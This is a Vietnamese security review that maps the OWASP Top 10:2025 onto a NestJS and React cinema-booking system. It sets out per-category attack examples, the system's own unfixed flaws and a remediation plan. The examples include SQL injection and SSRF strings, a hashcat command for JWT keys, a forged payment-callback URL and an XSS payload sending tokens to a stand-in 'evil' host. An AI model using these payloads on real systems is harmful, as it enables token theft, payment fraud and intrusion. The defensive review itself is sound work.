# OWASP Top 10:2025 — Tổng quan và áp dụng cho hệ thống đặt vé xem phim

> Phạm vi đánh giá: `backend-nodejs` (NestJS + TypeORM) và `frontend-reactjs` (React + Vite).
> Ngày lập: 21/11/2026. Phiên bản chuẩn: **OWASP Top 10:2025** (bản thứ 8, thay thế bản 2021).

## Mục lục

1. [OWASP và OWASP Top 10 là gì](#1-owasp-và-owasp-top-10-là-gì)
2. [Phương pháp xây dựng danh sách 2025](#2-phương-pháp-xây-dựng-danh-sách-2025)
3. [Thay đổi so với bản 2021](#3-thay-đổi-so-với-bản-2021)
4. [Phân tích từng hạng mục A01–A10](#4-phân-tích-từng-hạng-mục)
5. [Kiến trúc hệ thống được đánh giá](#5-kiến-trúc-hệ-thống-được-đánh-giá)
6. [Bảng tổng hợp hiện trạng](#6-bảng-tổng-hợp-hiện-trạng)
7. [Cách đọc các tài liệu chi tiết](#7-cách-đọc-các-tài-liệu-chi-tiết)

---

## 1. OWASP và OWASP Top 10 là gì

**OWASP** (Open Worldwide Application Security Project) là tổ chức phi lợi nhuận, cộng đồng mở, chuyên
về bảo mật phần mềm. Các sản phẩm nổi tiếng: OWASP Top 10, ASVS (Application Security Verification
Standard), Cheat Sheet Series, ZAP (công cụ quét), Juice Shop (ứng dụng luyện tập).

**OWASP Top 10** là *tài liệu nâng cao nhận thức* liệt kê 10 **nhóm rủi ro** bảo mật nghiêm trọng nhất
của ứng dụng web. Cần hiểu đúng ba điểm:

- Mỗi hạng mục là một **nhóm** gồm nhiều điểm yếu CWE (Common Weakness Enumeration), không phải một lỗ
  hổng đơn lẻ. Ví dụ A05 Injection gồm cả SQL Injection (CWE-89), XSS (CWE-79), OS Command Injection
  (CWE-78)…
- Đây là **mức tối thiểu**, không phải tiêu chuẩn kiểm thử đầy đủ. Muốn kiểm định nghiêm túc thì dùng
  ASVS.
- Thứ hạng phản ánh **tần suất xuất hiện + mức độ khai thác + tác động**, không phải "lỗi số 1 nguy hiểm
  hơn lỗi số 10" trong mọi trường hợp.

Thuật ngữ dùng trong tài liệu:

| Thuật ngữ | Nghĩa |
|---|---|
| CWE | Mã phân loại *điểm yếu* (nguyên nhân), ví dụ CWE-89 = SQL Injection |
| CVE | Mã định danh một *lỗ hổng cụ thể* trong một sản phẩm cụ thể, ví dụ CVE-2021-44228 (Log4Shell) |
| Incidence rate | Tỉ lệ ứng dụng được kiểm thử có ít nhất một CWE thuộc nhóm |
| IDOR | Insecure Direct Object Reference — truy cập đối tượng người khác chỉ bằng cách đổi ID |
| Fail-open / Fail-closed | Khi lỗi xảy ra hệ thống *cho qua* / *chặn lại* |

## 2. Phương pháp xây dựng danh sách 2025

- **Dữ liệu kiểm thử**: thu thập từ các tổ chức bảo mật và doanh nghiệp, ánh xạ tới **248 CWE** chia vào
  10 nhóm (trung bình ~25 CWE/nhóm). 8 hạng mục được chọn theo dữ liệu.
- **Khảo sát cộng đồng**: 2 hạng mục (A03 Software Supply Chain Failures và A09 Logging & Alerting
  Failures) được đưa lên nhờ khảo sát người làm nghề — vì những lỗi này khó phát hiện bằng công cụ quét
  tự động nên bị thiếu trong dữ liệu, dù tác động thực tế rất lớn.
- Xu hướng 2025: OWASP chuyển trọng tâm từ *triệu chứng* (ví dụ "lộ dữ liệu nhạy cảm") sang *nguyên
  nhân gốc* (ví dụ "lỗi mật mã", "xử lý ngoại lệ sai").

## 3. Thay đổi so với bản 2021

| 2025 | Hạng mục | 2021 | Ghi chú |
|---|---|---|---|
| A01 | Broken Access Control | A01 | Giữ hạng 1; **gộp SSRF** (A10:2021) vào |
| A02 | Security Misconfiguration | A05 | Tăng 3 bậc |
| A03 | Software Supply Chain Failures | A06 | **Mới**, mở rộng từ "Vulnerable and Outdated Components" |
| A04 | Cryptographic Failures | A02 | Giảm 2 bậc |
| A05 | Injection | A03 | Giảm 2 bậc; nhóm có nhiều CVE nhất |
| A06 | Insecure Design | A04 | Giảm 2 bậc |
| A07 | Authentication Failures | A07 | Đổi tên (bỏ "Identification and") |
| A08 | Software or Data Integrity Failures | A08 | Giữ nguyên |
| A09 | Security Logging & Alerting Failures | A09 | Đổi "Monitoring" thành "Alerting" — nhấn mạnh *cảnh báo* |
| A10 | Mishandling of Exceptional Conditions | — | **Mới**, 24 CWE về xử lý lỗi/ngoại lệ |

---

## 4. Phân tích từng hạng mục

### A01:2025 — Broken Access Control (Kiểm soát truy cập bị phá vỡ)

**Khái niệm.** Người dùng làm được việc *vượt quá quyền* của mình: xem/sửa dữ liệu của người khác, gọi
chức năng quản trị, nâng quyền. Từ 2025 nhóm này bao gồm cả **SSRF** — server bị lừa gửi request tới
địa chỉ nội bộ. Tỉ lệ xuất hiện trung bình 3,73%, 40 CWE.

**CWE tiêu biểu.** CWE-284 (Improper Access Control), CWE-285 (Improper Authorization), CWE-639
(Authorization Bypass Through User-Controlled Key — IDOR), CWE-269 (Improper Privilege Management),
CWE-200 (Exposure of Sensitive Information), CWE-352 (CSRF), CWE-918 (SSRF), CWE-22 (Path Traversal).

**Ví dụ tấn công.**
- *IDOR*: `GET /api/bookings/1001` → đổi thành `/api/bookings/1002` và xem được vé của người khác.
- *Leo thang dọc*: người dùng thường gọi thẳng `DELETE /api/admin/movies/5` vì server chỉ kiểm tra
  "đã đăng nhập" mà không kiểm tra "có phải admin".
- *Mass assignment*: gửi thêm `"role":"ADMIN"` trong body đăng ký.
- *SSRF*: chức năng "tải ảnh từ URL" bị truyền `http://169.254.169.254/latest/meta-data/` để đọc
  thông tin đám mây.

**Nguyên tắc phòng chống.** Mặc định từ chối (deny by default); kiểm tra quyền **ở server** cho từng
request và từng đối tượng (ownership check); chỉ nhận các trường được phép từ client (whitelist DTO);
không trả về trường nhạy cảm; ghi log và cảnh báo khi truy cập bị từ chối nhiều lần.

→ Chi tiết với hệ thống: [A01-broken-access-control.md](A01-broken-access-control.md)

### A02:2025 — Security Misconfiguration (Cấu hình bảo mật sai)

**Khái niệm.** Hệ thống *được viết đúng* nhưng *cấu hình sai*: để cấu hình mặc định, bật tính năng thừa,
thiếu header bảo mật, CORS quá rộng, thông báo lỗi chi tiết, tài khoản mặc định. Tỉ lệ trung bình 3,00%,
16 CWE.

**CWE tiêu biểu.** CWE-16 (Configuration), CWE-611 (XXE), CWE-942 (Permissive CORS Policy),
CWE-1004 (Cookie thiếu HttpOnly), CWE-614 (Cookie thiếu Secure), CWE-489 (Active Debug Code).

**Ví dụ tấn công.**
- CORS phản chiếu mọi `Origin` kèm `Access-Control-Allow-Credentials: true` → trang độc hại đọc được
  dữ liệu người dùng.
- Thiếu `Content-Security-Policy`, `X-Frame-Options` → XSS dễ khai thác hơn, clickjacking.
- Swagger/endpoint debug mở công khai trên production.

**Nguyên tắc phòng chống.** Quy trình hardening lặp lại được; cấu hình khác nhau cho dev/prod; tắt tính
năng thừa; header bảo mật (helmet); CORS whitelist chính xác; rà soát cấu hình tự động.

→ [A02-security-misconfiguration.md](A02-security-misconfiguration.md)

### A03:2025 — Software Supply Chain Failures (Lỗi chuỗi cung ứng phần mềm)

**Khái niệm.** Rủi ro đến từ *mọi thứ mình không tự viết*: thư viện npm (kể cả phụ thuộc bắc cầu),
công cụ build, CI/CD, IDE, registry. Chỉ 6 CWE nhưng có **điểm khai thác (8,17) và tác động (5,23)
trung bình cao nhất**.

**CWE.** CWE-1395 (Dependency on Vulnerable Third-Party Component), CWE-1104 (Unmaintained Third Party
Components), CWE-1329 (Component Not Updateable), CWE-1357 (Insufficiently Trustworthy Component),
CWE-477 (Use of Obsolete Function), CWE-1035.

**Ví dụ tấn công.**
- **Shai-Hulud (2025)**: sâu tự lan truyền trên npm — đánh cắp token của lập trình viên rồi tự phát hành
  phiên bản độc hại của các gói họ quản lý.
- **Log4Shell (CVE-2021-44228)**, **Struts 2 (CVE-2017-5638)**: lỗ hổng trong thư viện phổ biến.
- **SolarWinds (2019)**: bản cập nhật của nhà cung cấp chứa mã độc.
- *Typosquatting*: cài nhầm gói `expresss` thay vì `express`.

**Nguyên tắc phòng chống.** SBOM; lockfile + `npm ci`; `npm audit`/Dependabot/OSV; ghim phiên bản; gỡ
gói thừa; chỉ lấy gói từ nguồn tin cậy; bảo vệ pipeline (MFA, phân quyền); SRI cho script CDN.

→ [A03-software-supply-chain-failures.md](A03-software-supply-chain-failures.md)

### A04:2025 — Cryptographic Failures (Lỗi mật mã)

**Khái niệm.** Dữ liệu nhạy cảm không được bảo vệ đúng bằng mật mã: truyền không mã hóa, thuật toán yếu,
khóa yếu/cứng trong mã nguồn, băm mật khẩu sai cách, sinh số ngẫu nhiên không an toàn. Tỉ lệ trung bình
cao nhất trong 10 nhóm (3,80%), 32 CWE.

**CWE tiêu biểu.** CWE-327 (Broken or Risky Crypto Algorithm), CWE-328 (Weak Hash), CWE-330/338
(Insufficiently Random Values / Weak PRNG), CWE-321/798 (Hard-coded Key/Credentials), CWE-319
(Cleartext Transmission), CWE-916 (Password Hash With Insufficient Effort).

**Ví dụ tấn công.**
- Khóa ký JWT yếu (`secret123`) → brute-force offline bằng `hashcat -m 16500` → tự ký token admin.
- Mật khẩu băm MD5/SHA1 không salt → tra bảng cầu vồng.
- Refresh token lưu nguyên văn trong DB → lộ DB là lộ phiên đăng nhập.

**Nguyên tắc phòng chống.** TLS mọi nơi (HSTS); bcrypt/argon2 cho mật khẩu; khóa đủ dài lấy từ biến môi
trường/kho bí mật; `crypto.randomBytes` cho token; băm token trước khi lưu; so sánh hằng thời gian.

→ [A04-cryptographic-failures.md](A04-cryptographic-failures.md)

### A05:2025 — Injection (Chèn mã)

**Khái niệm.** Dữ liệu không tin cậy được gửi tới một *trình thông dịch* (SQL, HTML/JS trình duyệt, shell,
LDAP…) như một phần của câu lệnh. 38 CWE, nhóm có **nhiều CVE nhất**.

**CWE tiêu biểu.** CWE-89 (SQL Injection), CWE-79 (XSS), CWE-78 (OS Command Injection), CWE-94 (Code
Injection), CWE-917 (Expression Language Injection), CWE-943 (NoSQL Injection).

**Ví dụ tấn công.**
- SQLi: `?keyword=' OR 1=1 --` khi câu truy vấn được nối chuỗi.
- *LIKE wildcard injection*: tìm kiếm với `keyword=%` trả về toàn bộ bảng, hoặc `_%_%_%…` gây truy vấn
  chậm (DoS).
- Stored XSS: bài viết chứa `<img src=x onerror="fetch('//evil?c='+localStorage.token)">` hiển thị
  bằng `dangerouslySetInnerHTML` → đánh cắp token mọi người đọc.

**Nguyên tắc phòng chống.** Truy vấn tham số hóa / ORM; kiểm tra đầu vào theo **whitelist** (không phải
blacklist ký tự); mã hóa đầu ra theo ngữ cảnh (React tự escape khi dùng `{}`); sanitize HTML bằng
DOMPurify; CSP.

→ [A05-injection.md](A05-injection.md)

### A06:2025 — Insecure Design (Thiết kế không an toàn)

**Khái niệm.** Lỗ hổng nằm ở *thiết kế/nghiệp vụ*, không phải lỗi lập trình — dù code "đúng như thiết kế"
vẫn bị khai thác. Không thể vá bằng cấu hình; phải sửa từ mô hình mối đe dọa (threat modeling).

**CWE tiêu biểu.** CWE-840 (Business Logic Errors), CWE-841 (Improper Enforcement of Behavioral
Workflow), CWE-362 (Race Condition), CWE-770 (Allocation Without Limits), CWE-434 (Unrestricted File
Upload), CWE-602 (Client-Side Enforcement of Server-Side Security), CWE-799 (Improper Control of
Interaction Frequency).

**Ví dụ tấn công (rất sát với hệ thống đặt vé).**
- **Giữ ghế hàng loạt (seat scalping/hoarding)**: bot đặt giữ toàn bộ ghế của suất chiếu nhưng không
  thanh toán → người thật không mua được.
- **Race condition**: hai request đặt cùng một ghế gửi đồng thời đều thành công → bán trùng ghế.
- **Tin giá từ client**: client gửi `totalPrice: 1000` cho vé 100.000đ.
- **Bỏ bước quy trình**: gọi thẳng API "xác nhận vé" mà không qua bước thanh toán.

**Nguyên tắc phòng chống.** Threat modeling cho luồng quan trọng (đặt vé, thanh toán, đăng nhập); tính
giá ở server; khóa ghế có thời hạn + ràng buộc UNIQUE ở DB; giới hạn số ghế/lượt; kiểm thử ca lạm dụng.

→ [A06-insecure-design.md](A06-insecure-design.md)

### A07:2025 — Authentication Failures (Lỗi xác thực)

**Khái niệm.** Cơ chế xác minh *"bạn là ai"* bị yếu: cho đoán mật khẩu không giới hạn, chính sách mật khẩu
yếu, quản lý phiên/token sai, quên mật khẩu không an toàn, thiếu MFA. 36 CWE.

**CWE tiêu biểu.** CWE-287 (Improper Authentication), CWE-307 (Excessive Authentication Attempts),
CWE-521 (Weak Password Requirements), CWE-384 (Session Fixation), CWE-613 (Insufficient Session
Expiration), CWE-640 (Weak Password Recovery), CWE-204 (Observable Response Discrepancy — dò tài khoản).

**Ví dụ tấn công.**
- *Credential stuffing*: thử hàng triệu cặp email/mật khẩu bị lộ từ trang khác vào `/api/auth/login`.
- *Brute-force* mật khẩu yếu vì không có rate limit/khóa tài khoản.
- *Dò tài khoản*: thông báo "email không tồn tại" khác với "sai mật khẩu".
- Đăng xuất nhưng refresh token vẫn dùng được.

**Nguyên tắc phòng chống.** Rate limit + khóa tạm/CAPTCHA; chính sách mật khẩu theo NIST 800-63B (độ dài,
kiểm tra mật khẩu đã lộ); thông báo lỗi chung; thu hồi token khi đăng xuất/đổi mật khẩu; xoay vòng
refresh token; MFA cho admin.

→ [A07-authentication-failures.md](A07-authentication-failures.md)

### A08:2025 — Software or Data Integrity Failures (Lỗi toàn vẹn phần mềm/dữ liệu)

**Khái niệm.** Hệ thống tin vào dữ liệu hoặc mã mà **không kiểm chứng tính toàn vẹn**: callback thanh toán
không kiểm chữ ký, deserialization không an toàn, cập nhật không ký, script CDN không có SRI, dữ liệu
quan trọng lưu ở client.

**CWE tiêu biểu.** CWE-345 (Insufficient Verification of Data Authenticity), CWE-347 (Improper
Verification of Cryptographic Signature), CWE-502 (Deserialization of Untrusted Data), CWE-494
(Download of Code Without Integrity Check), CWE-829 (Inclusion of Functionality from Untrusted Control
Sphere), CWE-565 (Reliance on Cookies without Validation).

**Ví dụ tấn công.**
- **Giả mạo callback cổng thanh toán**: kẻ tấn công tự gọi
  `/api/payment/vnpay-return?vnp_ResponseCode=00&vnp_TxnRef=<mã đơn>` → server đánh dấu đơn "đã thanh
  toán" dù không trả tiền. Đây là lý do VNPay ký tham số bằng HMAC-SHA512 (`vnp_SecureHash`).
- Thư viện JS nạp từ CDN bị chiếm → chèn mã đánh cắp thẻ (kiểu Magecart).

**Nguyên tắc phòng chống.** Kiểm tra chữ ký số/HMAC mọi dữ liệu từ bên thứ ba; đối chiếu số tiền và trạng
thái đơn; idempotency; SRI; ký gói phát hành; không deserialize dữ liệu không tin cậy.

→ [A08-software-data-integrity-failures.md](A08-software-data-integrity-failures.md)

### A09:2025 — Security Logging & Alerting Failures (Lỗi ghi log và cảnh báo)

**Khái niệm.** Không ghi lại, không giám sát, **không cảnh báo** các sự kiện bảo mật → tấn công diễn ra
mà không ai biết. Bản 2025 nhấn mạnh: *có log mà không có cảnh báo thì gần như vô dụng*. 5 CWE.

**CWE.** CWE-778 (Insufficient Logging), CWE-117 (Improper Output Neutralization for Logs — log
injection), CWE-223 (Omission of Security-relevant Information), CWE-532 (Sensitive Information in Log
File), CWE-221.

**Ví dụ tấn công.**
- Credential stuffing chạy hàng tuần nhưng không có log đăng nhập thất bại.
- Kẻ tấn công chèn `\n` vào username để làm giả dòng log (log forging).
- Log ghi cả mật khẩu/token → lộ khi log bị đọc.

**Nguyên tắc phòng chống.** Log có cấu trúc (JSON) cho sự kiện: đăng nhập thành/bại, từ chối truy cập,
thay đổi quyền, thanh toán; không log bí mật; tập trung log; ngưỡng cảnh báo; nhật ký kiểm toán cho
thao tác admin.

→ [A09-logging-alerting-failures.md](A09-logging-alerting-failures.md)

### A10:2025 — Mishandling of Exceptional Conditions (Xử lý sai tình huống ngoại lệ)

**Khái niệm (mới).** Ứng dụng không *ngăn*, không *phát hiện*, hoặc *phản ứng sai* khi gặp tình huống bất
thường: ngoại lệ không bắt, lỗi lộ thông tin, **fail-open**, giao dịch nhiều bước hỏng giữa chừng không
rollback. OWASP tóm tắt: *"Bất cứ khi nào ứng dụng không chắc lệnh tiếp theo là gì, một tình huống ngoại
lệ đã bị xử lý sai."* 24 CWE; tỉ lệ cao nhất 20,67%; 769.581 lần xuất hiện; 3.416 CVE.

**CWE tiêu biểu.** CWE-209 (Error Message Containing Sensitive Information), CWE-248 (Uncaught
Exception), CWE-252 (Unchecked Return Value), CWE-390/391 (Error Condition Without Action), CWE-396
(Catch Generic Exception), CWE-460 (Improper Cleanup on Thrown Exception), CWE-476 (NULL Pointer
Dereference), CWE-636 (Not Failing Securely — "Failing Open"), CWE-703/754/755, CWE-756 (Missing Custom
Error Page).

**Ví dụ tấn công.**
- *Lộ thông tin*: lỗi DB chi tiết trả về client giúp kẻ tấn công tinh chỉnh SQLi.
- *Hỏng trạng thái giao dịch*: đặt vé gồm "giữ ghế → tạo đơn → trừ điểm" lỗi ở bước 2 nhưng ghế vẫn bị
  giữ / điểm vẫn bị trừ.
- *Fail-open*: lỗi khi xác minh token bị nuốt và request vẫn được cho qua.
- *Cạn tài nguyên*: ngoại lệ khi upload không giải phóng file tạm → DoS dần.

**Nguyên tắc phòng chống.** Bắt lỗi tại chỗ phát sinh và xử lý có ý nghĩa; global exception filter làm
lưới an toàn; thông báo lỗi chung cho người dùng nhưng log chi tiết ở server; **fail closed**; transaction
toàn phần (rollback); rate limit; giám sát lỗi lặp lại.

→ [A10-mishandling-exceptional-conditions.md](A10-mishandling-exceptional-conditions.md)

---

## 5. Kiến trúc hệ thống được đánh giá

```
┌──────────────── Trình duyệt ────────────────┐        ┌────────── backend-nodejs (:8082) ──────────┐
│ frontend-reactjs (React 19 + Vite, :5173)   │  HTTP  │ NestJS 11 / Express 5                       │
│ • axios + interceptor refresh token         │──────► │ • SecurityMiddleware: JWT HS256 (Bearer)    │──► PostgreSQL (TypeORM)
│ • accessToken/refreshToken/role/userId      │  JSON  │ • SpringErrorFilter: mọi lỗi → 401          │──► Cloudinary (ảnh)
│   lưu trong localStorage                    │        │ • Modules: account (auth, user, booking,    │──► SMTP (email xác thực)
└──────────────┬──────────────────────────────┘        │   payment, chatbot), catalog, scheduling    │──► Dịch vụ AI Python (chatbot)
               │ redirect                               └──────────────────▲──────────────────────────┘
               ▼                                                           │ (chưa có IPN)
        VNPay (cổng thanh toán) ── Return URL qua trình duyệt ─────────────┘
```

**Ranh giới tin cậy** (trust boundary), nơi dữ liệu đi từ vùng không tin cậy vào vùng tin cậy:
1. Trình duyệt → API: mọi tham số, body, header (kể cả `userId`, giá vé, `role`).
2. VNPay → trình duyệt → API: tham số trả về sau thanh toán.
3. API → dịch vụ ngoài (AI, Cloudinary, SMTP): phản hồi và lỗi của dịch vụ ngoài.

**Phân quyền hiện tại:** chỉ có hai mức, *công khai* (danh sách ở
[security.middleware.ts:16-31](../../backend-nodejs/src/auth/security.middleware.ts#L16-L31)) và *đã đăng
nhập*. Không có route nào yêu cầu vai trò `ROLE_ADMIN`.

**Ghi chú về nguồn gốc mã:** `backend-nodejs` được chuyển 1:1 từ `backend-spring-boot` để giữ nguyên hành
vi. Nhiều lỗ hổng được đánh dấu `// JAVA-PARITY` trong code, tức là **cố ý giữ giống bản Java**. Vì vậy
phần lớn phát hiện trong tài liệu này **cũng đúng với backend Spring Boot**. Một số biện pháp được bổ sung
riêng ở bản NestJS được đánh dấu `NOT IN JAVA` (ví dụ khóa dòng chống bán trùng ghế, A06).

## 6. Bảng tổng hợp hiện trạng

| Hạng mục | Mức rủi ro | Đã có (tiêu biểu) | Lỗ hổng chính | Số phát hiện |
|---|---|---|---|---|
| [A01](A01-broken-access-control.md) Broken Access Control | **Nghiêm trọng** | Mặc định từ chối route lạ; đổi mật khẩu gắn với người đăng nhập | Không phân quyền admin; đăng ký nhận `role`/`id` → tự lên admin, chiếm tài khoản; IDOR vé/hồ sơ; `/bookings/book` công khai | 12 |
| [A02](A02-security-misconfiguration.md) Security Misconfiguration | Cao | Tắt `X-Powered-By`; CORS không dùng `*`; bí mật bắt buộc từ env | Không helmet/CSP/HSTS; HTTP; body 20 MB; lỗi nội bộ trả về client | 10 |
| [A03](A03-software-supply-chain-failures.md) Supply Chain Failures | Trung bình | Lockfile được commit; pnpm chặn script cài đặt | `xlsx@0.18.5` có CVE; 3 lỗi moderate qua typeorm; không CI/Dependabot/SBOM | 7 |
| [A04](A04-cryptographic-failures.md) Cryptographic Failures | Trung bình | bcrypt; JWT ghim thuật toán; HMAC-SHA512 khi gửi VNPay | Token trong `localStorage`; refresh token lưu nguyên văn; không kiểm tra độ mạnh `JWT_SECRET` | 8 |
| [A05](A05-injection.md) Injection | Trung bình | **Không có SQLi** (tham số hóa toàn bộ); **không có XSS ở React** | XSS trang xác thực email; HTML injection trong email; `LIKE` không escape; validator dạng danh sách đen | 7 |
| [A06](A06-insecure-design.md) Insecure Design | **Nghiêm trọng** | Khóa dòng chống bán trùng ghế; vé PENDING tự hết hạn | **Client tự định giá vé**; có luồng tạo vé không qua thanh toán; giữ ghế hàng loạt; vòng lặp mã đơn vô hạn | 10 |
| [A07](A07-authentication-failures.md) Authentication Failures | Cao | Access token 3 phút; refresh token thu hồi được; đăng xuất xóa token ở server | Không rate limit/khóa tài khoản; dò được username; không chính sách mật khẩu ở server; đổi mật khẩu không thu hồi phiên | 11 |
| [A08](A08-software-data-integrity-failures.md) Integrity Failures | **Nghiêm trọng** | URL thanh toán được ký; Return URL lấy từ cấu hình | **Callback VNPay không kiểm chữ ký, không kiểm số tiền/trạng thái** → nhận vé không trả tiền, hủy vé người khác | 9 |
| [A09](A09-logging-alerting-failures.md) Logging & Alerting | Cao | Lỗi 5xx được ghi kèm stack | Không log sự kiện bảo mật/thanh toán; không audit thao tác admin; không cảnh báo | 8 |
| [A10](A10-mishandling-exceptional-conditions.md) Exceptional Conditions | Trung bình | Bộ lọc lỗi toàn cục; transaction cho đặt vé/thanh toán | Mọi lỗi → 401 (frontend gửi lại request); không timeout dịch vụ ngoài; thao tác avatar không an toàn; thiếu ErrorBoundary | 15 |

### Lộ trình khắc phục đề xuất (theo thứ tự ưu tiên)

| Ưu tiên | Việc cần làm | Sửa các mục | Công sức |
|---|---|---|---|
| 1 | Kiểm tra `vnp_SecureHash` + số tiền + trạng thái; thêm endpoint IPN | A08-1…6 | 1 ngày |
| 2 | Phân quyền `ROLE_ADMIN` cho `/api/admin/**`; tách API `/api/users/me` | A01-1, A01-4, A01-5, A01-11 | 1 ngày |
| 3 | DTO + `ValidationPipe(whitelist)` cho đăng ký/cập nhật hồ sơ | A01-2, A01-3, A08-7, A05-4 | 0,5 ngày |
| 4 | Server tự tính giá; bỏ luồng `/bookings/book` công khai; giới hạn ghế/đơn | A06-1…3, A01-8 | 1 ngày |
| 5 | Kiểm tra sở hữu cho vé/đơn/chatbot; mã đơn ngẫu nhiên; ràng buộc UNIQUE ở DB | A01-6, A01-7, A01-9, A06-4…8 | 1 ngày |
| 6 | Rate limit + khóa tài khoản; thông báo lỗi đồng nhất; chính sách mật khẩu ở server | A07-1…4 | 0,5 ngày |
| 7 | Log sự kiện bảo mật có cấu trúc + audit log + luật cảnh báo | A09-1…7 | 1 ngày |
| 8 | Exception filter trả đúng mã lỗi; timeout dịch vụ ngoài; ErrorBoundary | A10-1…15, A02-7 | 0,5 ngày |
| 9 | Helmet, CSP, CORS theo môi trường, giới hạn body | A02-1…6 | 0,5 ngày |
| 10 | Refresh token: băm + xoay vòng + cookie HttpOnly; thu hồi phiên khi đổi mật khẩu | A04-1, A04-2, A07-5, A07-7 | 1 ngày |
| 11 | Thay `xlsx`; CI audit + Dependabot | A03-1…7 | 0,5 ngày |

Các mục 1–5 chặn những lỗ hổng cho phép **mất tiền, leo thang quyền hoặc phá dữ liệu** chỉ bằng `curl`.
Nên hoàn thành các mục này trước khi đưa hệ thống ra môi trường thật.

## 7. Cách đọc các tài liệu chi tiết

Mỗi file `A0x-*.md` có cùng cấu trúc:

1. **Tóm tắt hạng mục** — nhắc lại ngắn gọn khái niệm.
2. **Phương pháp tấn công** — các kỹ thuật cụ thể áp dụng vào hệ thống đặt vé, kèm request mẫu.
3. **Hệ thống đã có gì** — các biện pháp phòng thủ đang tồn tại, dẫn `file:dòng`.
4. **Hệ thống chưa có gì** — lỗ hổng/thiếu sót, dẫn `file:dòng`, đánh mức độ (Nghiêm trọng / Cao /
   Trung bình / Thấp).
5. **Các bước khắc phục** — theo thứ tự ưu tiên, kèm code mẫu NestJS (backend) và React (frontend).
6. **Cách kiểm chứng** — lệnh `curl`/thao tác để kiểm tra trước và sau khi sửa.

Đường dẫn `file:dòng` tính từ thư mục gốc repo, tại commit `93fd0f3`.

## Tài liệu tham khảo

- OWASP Top 10:2025 — <https://top10.owasp.org/2025/>
- OWASP ASVS 5.0 — <https://owasp.org/www-project-application-security-verification-standard/>
- OWASP Cheat Sheet Series — <https://cheatsheetseries.owasp.org/>
- MITRE CWE — <https://cwe.mitre.org/>
- NIST SP 800-63B (Digital Identity Guidelines — Authentication)
